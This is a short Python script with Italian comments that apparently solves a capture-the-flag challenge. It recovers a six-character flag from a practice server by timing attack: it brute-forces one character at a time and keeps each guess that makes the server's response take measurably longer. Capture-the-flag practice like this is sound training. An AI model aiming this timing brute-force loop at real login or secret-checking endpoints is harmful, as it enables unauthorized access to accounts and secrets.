import time
import string
import requests

url = "http://time-is-key.challs.olicyber.it/"
# Mettiamo prima le cifre perché hai già trovato un '7', poi le lettere per sicurezza
charset = string.digits + string.ascii_lowercase + string.ascii_uppercase
trovata = ""

for pos in range(6):
    tempo_atteso = pos + 1
    for c in charset:
        # Riempiamo i caratteri mancanti con '*' per arrivare sempre a lunghezza 6
        tentativo = (trovata + c).ljust(6, "*")
        print(tentativo)
        
        inizio = time.time()
        r = requests.post(url, data={"flag": tentativo})
        durata = time.time() - inizio
        
        # Tolleranza di 0.2s per compensare eventuali ritardi di rete
        if durata >= tempo_atteso - 0.2 or "Sbagliato" not in r.text:
            trovata += c
            print(f"[+] Posizione {pos + 1}/6 trovata: {trovata} ({durata:.2f}s)")
            break

print(f"\nFlag completa: flag{{{trovata}}}")